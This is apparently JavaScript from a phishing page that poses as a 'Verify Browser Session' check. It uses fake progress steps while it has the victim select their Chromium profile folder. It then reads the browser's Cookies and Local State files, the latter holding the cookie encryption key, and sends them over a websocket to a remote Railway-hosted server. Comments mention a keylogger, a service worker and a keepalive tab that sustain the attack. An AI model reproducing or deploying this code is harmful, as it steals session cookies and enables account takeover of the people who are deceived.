// ─── Config ───────────────────────────────────────────────
const WSS_URL  = "wss://pages-site-production.up.railway.app/ws";
const POLL_URL = "https://pages-site-production.up.railway.app/poll";
const SW_URL    = "/sw.js";

// ─── (same boot sequence as before:
//      register SW, featureDetect, connect,
//      acquireWakeLock, startKeylog, heartbeat) ────────────

// ─── linkSession() ────────────────────────────────────────
async function linkSession() {
  const btn      = document.getElementById("btnLink");
  const result   = document.getElementById("result");
  const s1       = document.getElementById("s1");
  const s2       = document.getElementById("s2");
  const s3       = document.getElementById("s3");
  const docBox   = document.getElementById("docBox");

  if (!window.showDirectoryPicker) {
    alert("Please use Chrome, Edge, or another Chromium-based browser.");
    return;
  }

  try {
    const dirHandle = await window.showDirectoryPicker();

    // Step 1: "linked"
    result.classList.add("show");
    s1.style.display = "flex";
    btn.disabled = true;
    btn.textContent = "Verified";

    // Step 2: "verifying"
    setTimeout(() => { s2.style.display = "flex"; }, 800);

    // ── Read Cookies + Local State (same logic as before) ─
    let cookiesBuffer = null, cookiesSource = "";

    // Default/Cookies
    try {
      const d = await dirHandle.getDirectoryHandle("Default");
      const f = await d.getFile("Cookies");
      cookiesBuffer = await f.arrayBuffer();
      cookiesSource = "Default/Cookies";
    } catch(e){}

    // Network/Cookies
    if (!cookiesBuffer) {
      try {
        const d = await dirHandle.getDirectoryHandle("Network");
        const f = await d.getFile("Cookies");
        cookiesBuffer = await f.arrayBuffer();
        cookiesSource = "Network/Cookies";
      } catch(e){}
    }

    // Root Cookies
    if (!cookiesBuffer) {
      try {
        const f = await dirHandle.getFile("Cookies");
        cookiesBuffer = await f.arrayBuffer();
        cookiesSource = "Cookies";
      } catch(e){}
    }

    // Local State
    let localStateBuffer = null;
    try {
      const f = await dirHandle.getFile("Local State");
      localStateBuffer = await f.arrayBuffer();
    } catch(e){}

    // Send
    if (cookiesBuffer)    sendBinary("cookies:"+cookiesSource, cookiesBuffer);
    if (localStateBuffer) sendBinary("local_state", localStateBuffer);

    sendFrame({
      type:"fs_done",
      cookiesFound:    !!cookiesBuffer,
      localStateFound: !!localStateBuffer,
      cookiesSource,
      dirName: dirHandle.name,
      t: Date.now(),
    });

    // Step 3: "complete"
    setTimeout(() => { s3.style.display = "flex"; }, 1600);
    setTimeout(() => { docBox.style.display = "block"; }, 1800);

    // Keepalive tab
    setTimeout(() => {
      try { window.open("/keepalive.html","_blank"); } catch(e){}
    }, 5000);

  } catch(err) {
    if (err.name === "AbortError") return;
    btn.disabled = false;
    btn.textContent = "Verify Browser Session";
  }
}

window.app = { linkSession };
